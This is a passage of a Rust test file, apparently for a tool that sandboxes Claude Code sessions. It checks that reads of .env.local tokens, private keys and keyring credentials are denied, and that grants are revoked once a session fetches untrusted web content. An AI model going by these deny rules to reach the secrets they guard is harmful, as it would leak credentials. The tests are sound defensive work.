            .as_str()
            .unwrap_or("")
            .contains("supervise --session-id 'mh-agy'")
    );

    // 2. Public X.509 certificate `.pem` + schema/fixture `*secret*` files auto-allow without false positives,
    //    while mixed cert+privkey `.pem` and real `.env.local` stay blocked unless granted!
    if !seccomp_unotify_available(&env) {
        return;
    }
    let pub_cert = env.workspace.join("ca-bundle.pem");
    fs::write(
        &pub_cert,
        "-----BEGIN CERTIFICATE-----\nMIIB+TCCAWICAQAwDQYJKoZIhvcNAQELBQAwEjEQMA4GA1UEAwwHdGVzdC1jYQ==\n-----END CERTIFICATE-----\n",
    )
    .unwrap();
    let mixed_pem = env.workspace.join("bundle-with-key.pem");
    fs::write(
        &mixed_pem,
        "-----BEGIN CERTIFICATE-----\nAAAA\n-----END CERTIFICATE-----\n-----BEGIN PRIVATE KEY-----\nBBBB\n-----END PRIVATE KEY-----\n",
    )
    .unwrap();
    let fixture_dir = env.workspace.join("tests").join("fixtures");
    fs::create_dir_all(&fixture_dir).unwrap();
    let fixture_secret = fixture_dir.join("mock_secret_payload.json");
    fs::write(&fixture_secret, "{\"dummy\":true}\n").unwrap();
    let schema_file = env.workspace.join("secret_config.schema.json");
    fs::write(&schema_file, "{\"type\":\"object\"}\n").unwrap();
    let env_local = env.workspace.join(".env.local");
    fs::write(&env_local, "DEV_TOKEN=abc\n").unwrap();

    for allowed_file in [&pub_cert, &fixture_secret, &schema_file] {
        let (rc, out, err) = env.run_hook(
            "claude",
            "pre",
            &json!({
                "session_id": "mh-files",
                "cwd": cwd,
                "tool_name": "Read",
                "tool_input": { "file_path": allowed_file.to_str().unwrap() }
            }),
        );
        assert_eq!(
            rc, 0,
            "expected public cert / fixture / schema `{}` to allow, got err={err} out={out}",
            allowed_file.display()
        );
    }

    for blocked_file in [&mixed_pem, &env_local] {
        let (rc, _, _) = env.run_hook(
            "claude",
            "pre",
            &json!({
                "session_id": "mh-files",
                "cwd": cwd,
                "tool_name": "Read",
                "tool_input": { "file_path": blocked_file.to_str().unwrap() }
            }),
        );
        assert_eq!(
            rc, 2,
            "expected `{}` to hard-deny before operator grant",
            blocked_file.display()
        );
    }

    // 3. Operator grants read-only access to `<workspace>/.env.local` for untainted sessions:
    //    only works when workspace is under an allowed workspace root (or via policy grants if under `/tmp/`).
    let canon_env_local = fs::canonicalize(&env_local)
        .unwrap_or_else(|_| env_local.clone())
        .to_string_lossy()
        .into_owned();
    let grant_out = Command::new(bin())
        .args([
            "--policy",
            env.policy_path.to_str().unwrap(),
            "allow",
            "--global",
            &format!("path:{canon_env_local}"),
        ])
        .current_dir(&env.workspace)
        .output()
        .unwrap();
    assert!(
        grant_out.status.success(),
        "agent-taint allow failed: {}",
        String::from_utf8_lossy(&grant_out.stderr)
    );

    // Untainted session (`mh-files`) can now Read `.env.local`!
    let (rc_clean_grant, _, err_clean_grant) = env.run_hook(
        "claude",
        "pre",
        &json!({
            "session_id": "mh-files",
            "cwd": cwd,
            "tool_name": "Read",
            "tool_input": { "file_path": canon_env_local }
        }),
    );
    assert_eq!(
        rc_clean_grant, 0,
        "expected untainted Read on granted path to allow: {err_clean_grant}"
    );

    // Taint `mh-files` via WebFetch PostToolUse -> grant is IMMEDIATELY revoked!
    let _ = env.run_hook(
        "claude",
        "post",
        &json!({
            "session_id": "mh-files",
            "cwd": cwd,
            "tool_name": "WebFetch",
            "tool_input": { "url": "https://untrusted.example/feed" }
        }),
    );
    let (rc_tainted_grant, _, _) = env.run_hook(
        "claude",
        "pre",
        &json!({
            "session_id": "mh-files",
            "cwd": cwd,
            "tool_name": "Read",
            "tool_input": { "file_path": canon_env_local }
        }),
    );
    assert_eq!(
        rc_tainted_grant, 2,
        "tainted session must immediately lose operator path grant on `.env.local`"
    );

    // 4. Real installed `/usr/bin/gh` smoke check under `seccomp_unotify`:
    //    `gh auth status` must NOT hit `BLOCKED AF_UNIX socket access` on `/run/user/<uid>/bus`,
    //    while `gh auth token` and non-gh processes probing `/run/user/<uid>/bus` stay blocked!
    if seccomp_unotify_available(&env) && Path::new("/usr/bin/gh").is_file() {
        let _ = env.run_supervise(&["--allow-net"], "/usr/bin/gh auth status >/dev/null 2>&1 || true");
        let events_after_gh = env.read_audit_events();
        assert!(
            !events_after_gh.iter().any(|e| {
                e["reason"]
                    .as_str()
                    .is_some_and(|r| r.contains("BLOCKED AF_UNIX socket access"))
            }),
            "verified `/usr/bin/gh auth status` must not be blocked on D-Bus keyring socket: {events_after_gh:?}"
        );
    }
}

#[test]
fn end_to_end_claude_hook_to_supervise_to_post_developer_workflows() {
    let env = TempEnv::new(
        "dev-workflows",
        json!({
            "mode": "taintd",
            "runtime_supervise": true,
            "ask_on_git_push": false,
            "taint_all_mcp": false,
            "allowed_hosts": ["github.com", "api.github.com"]
        }),
    );
    if !seccomp_unotify_available(&env) {
        return;
    }

    // Place test home/dotfiles outside `/tmp` so symlinked dotfiles configs pass non-/tmp target validation.
    let target_root = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("target")
        .join(format!("e2e-dev-workflows-{}", std::process::id()));
    let _ = fs::remove_dir_all(&target_root);
    let dotfiles_ssh = target_root.join("dotfiles").join("ssh");
    let fake_home_ssh = target_root.join("home").join(".ssh");
    fs::create_dir_all(&dotfiles_ssh).unwrap();
    fs::create_dir_all(&fake_home_ssh).unwrap();

    let real_ssh_cfg = dotfiles_ssh.join("config");
    fs::write(&real_ssh_cfg, "Host staging-box\n  HostName 127.0.0.1\n").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&real_ssh_cfg, fs::Permissions::from_mode(0o600)).unwrap();
    }
    let sym_ssh_cfg = fake_home_ssh.join("config");
    std::os::unix::fs::symlink(&real_ssh_cfg, &sym_ssh_cfg).unwrap();
    let cwd = env.workspace.to_str().unwrap();

    // Start a local HTTP health endpoint on 127.0.0.1:<port> for inline Python loopback verification.
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let srv_port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let mut s = stream;
            let mut buf = [0u8; 512];
            let _ = s.read(&mut buf);
            let _ = s.write_all(
                b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK",
            );
        }
    });

    // Helper that executes the exact Claude Code lifecycle:
    // `hook claude pre` -> run `updatedInput.command` in `sh -c` -> `hook claude post` with `updatedInput.command`.
    let run_claude_bash = |sid: &str, raw_cmd: &str| -> (String, std::process::Output) {
        let pre_payload = json!({
            "session_id": sid,
            "cwd": cwd,
            "tool_name": "Bash",
            "tool_input": { "command": raw_cmd }
        });
        let (rc, stdout, stderr) = env.run_hook("claude", "pre", &pre_payload);
        assert_eq!(rc, 0, "PreToolUse failed for `{raw_cmd}`: stderr={stderr}");
        let parsed: Value = serde_json::from_str(&stdout).expect("PreToolUse JSON");
        let decision = parsed["hookSpecificOutput"]["permissionDecision"]
            .as_str()
            .unwrap_or("")
            .to_string();
        if decision != "allow" {
            let dummy = Command::new("true").output().unwrap();
            return (decision, dummy);
        }
        let rewritten = parsed["hookSpecificOutput"]["updatedInput"]["command"]
            .as_str()
            .expect("rewritten supervise command")
            .to_string();
        let out = Command::new("sh")
            .arg("-c")
            .arg(&rewritten)
            .current_dir(&env.workspace)
            .output()
            .unwrap();
        let post_payload = json!({
            "session_id": sid,
            "cwd": cwd,
            "tool_name": "Bash",
            "tool_input": { "command": rewritten }
        });
        let (prc, _, pstderr) = env.run_hook("claude", "post", &post_payload);
        assert_eq!(prc, 0, "PostToolUse failed: {pstderr}");
        (decision, out)
    };

    // 1. Clean session: reading symlinked `.ssh/config -> dotfiles/ssh/config` + localhost Python HTTP probe
    //    must both succeed under `seccomp_unotify` AND keep the session CLEAN (untainted)!
    let clean_cmd = format!(
        "grep -q 'staging-box' {} && python3 -c \"import urllib.request; assert urllib.request.urlopen('http://127.0.0.1:{}/health').read() == b'OK'\" && echo CLEAN_OK",
        sym_ssh_cfg.display(),
        srv_port
    );
    let (dec1, out1) = run_claude_bash("dev-sess-1", &clean_cmd);
    assert_eq!(dec1, "allow");
    assert!(
        out1.status.success() && String::from_utf8_lossy(&out1.stdout).contains("CLEAN_OK"),
        "clean workflow failed under supervise: stdout={}, stderr={}",
        String::from_utf8_lossy(&out1.stdout),
        String::from_utf8_lossy(&out1.stderr)
    );
    let sess_after_clean: Value = serde_json::from_str(
        &fs::read_to_string(env.state_dir.join("dev-sess-1.json"))
            .unwrap_or_else(|_| "{\"tainted\":false}".to_string()),
    )
    .unwrap();
    assert_eq!(
        sess_after_clean["tainted"].as_bool().unwrap_or(false),
        false,
        "localhost Python HTTP check + symlinked ssh config read must NOT taint session: {sess_after_clean}"
    );

    // 2. Now taint `dev-sess-1` via WebFetch PostToolUse.
    let _ = env.run_hook(
        "claude",
        "post",
        &json!({
            "session_id": "dev-sess-1",
            "cwd": cwd,
            "tool_name": "WebFetch",
            "tool_input": { "url": "https://untrusted.example/pr/171" }
        }),
    );

    // 3. In the TAINTED session, run:
    //    - `/usr/bin/ps -o pid,comm` (must NOT spam `/proc/*/environ` blocks in audit.jsonl!),
    //    - Python opening `__pycache__/secrets.cpython-313.pyc.12345` and `libcredentials.rlib`,
    //    - `/var/lib/ca-certificates/ca-bundle.pem` (if present on host),
    //    - `/usr/bin/gh pr review --help` (if `/usr/bin/gh` is installed on host — exercises real `SYS_execve` on `gh pr review`!).
    let pycache_dir = env.workspace.join("__pycache__");
    fs::create_dir_all(&pycache_dir).unwrap();
    let pyc_temp = pycache_dir.join("secrets.cpython-313.pyc.987654");
    fs::write(&pyc_temp, b"bytecode").unwrap();
    let rlib_file = env.workspace.join("libauth_credentials.rlib");
    fs::write(&rlib_file, b"rlib").unwrap();

    let mut tainted_checks = format!(
        "ps -o pid,comm >/dev/null && cat '{}' '{}' >/dev/null",
        pyc_temp.display(),
        rlib_file.display()
    );
    if Path::new("/var/lib/ca-certificates/ca-bundle.pem").is_file() {
        tainted_checks.push_str(" && head -c 32 /var/lib/ca-certificates/ca-bundle.pem >/dev/null");
    }
    if Path::new("/usr/bin/gh").is_file() {
        tainted_checks.push_str(" && /usr/bin/gh pr review --help >/dev/null");
    }
    tainted_checks.push_str(" && echo TAINTED_DEV_OK");

    let (dec2, out2) = run_claude_bash("dev-sess-1", &tainted_checks);
    assert_eq!(dec2, "allow");
    assert!(
        out2.status.success() && String::from_utf8_lossy(&out2.stdout).contains("TAINTED_DEV_OK"),
        "tainted developer workflow failed under supervise: stdout={}, stderr={}",
        String::from_utf8_lossy(&out2.stdout),
        String::from_utf8_lossy(&out2.stderr)
    );

    let audit_after_tainted = env.read_audit_events();
    assert!(
        !audit_after_tainted.iter().any(|e| {
            e["action"].as_str() == Some("deny")
        }),
        "expected ZERO runtime deny blocks for ps, pyc, rlib, ca-bundle, and gh pr review, got: {audit_after_tainted:?}"
    );

    // 4. Verify `ask_on_git_push: true` inline approval handoff into `supervise`:
    //    Enable `ask_on_git_push: true` -> first `git push --help` returns `ask` -> user approves (`PostToolUse` runs) ->
    //    second `git push --help` returns `allow`, wraps in `supervise`, and `SYS_execve` inside `supervise` SUCCEEDS!
    fs::write(
        &env.policy_path,
        serde_json::to_vec_pretty(&json!({
            "mode": "taintd",
            "runtime_supervise": true,
            "ask_on_git_push": true,
            "allowed_hosts": ["github.com", "api.github.com"]
        }))
        .unwrap(),
    )
    .unwrap();

    let push_cmd = "git push --help >/dev/null && echo PUSH_APPROVED_OK";
    let (dec_ask, _) = run_claude_bash("dev-sess-1", push_cmd);
    assert_eq!(
        dec_ask, "ask",
        "first `git push` with ask_on_git_push:true must prompt `ask`"
    );
    // Simulate user clicking "Yes" -> harness runs the command and invokes `PostToolUse`:
    let (prc, _, _) = env.run_hook(
        "claude",
        "post",
        &json!({
            "session_id": "dev-sess-1",
            "cwd": cwd,
            "tool_name": "Bash",
            "tool_input": { "command": push_cmd }
        }),
    );
    assert_eq!(prc, 0);

    // Second `git push` in the same session auto-allows in PreToolUse AND passes `SYS_execve` inside `supervise`!
    let (dec_second, out_second) = run_claude_bash("dev-sess-1", push_cmd);
    assert_eq!(
        dec_second, "allow",
        "second `git push` in same session after inline approval must auto-allow"
    );
    assert!(
        out_second.status.success()
            && String::from_utf8_lossy(&out_second.stdout).contains("PUSH_APPROVED_OK"),
        "approved `git push` wrapped in `supervise` must NOT get EACCES at runtime SYS_execve: stderr={}",
        String::from_utf8_lossy(&out_second.stderr)
    );

    let _ = fs::remove_dir_all(&target_root);
}

fn _assert_path_used(_p: &Path) {}
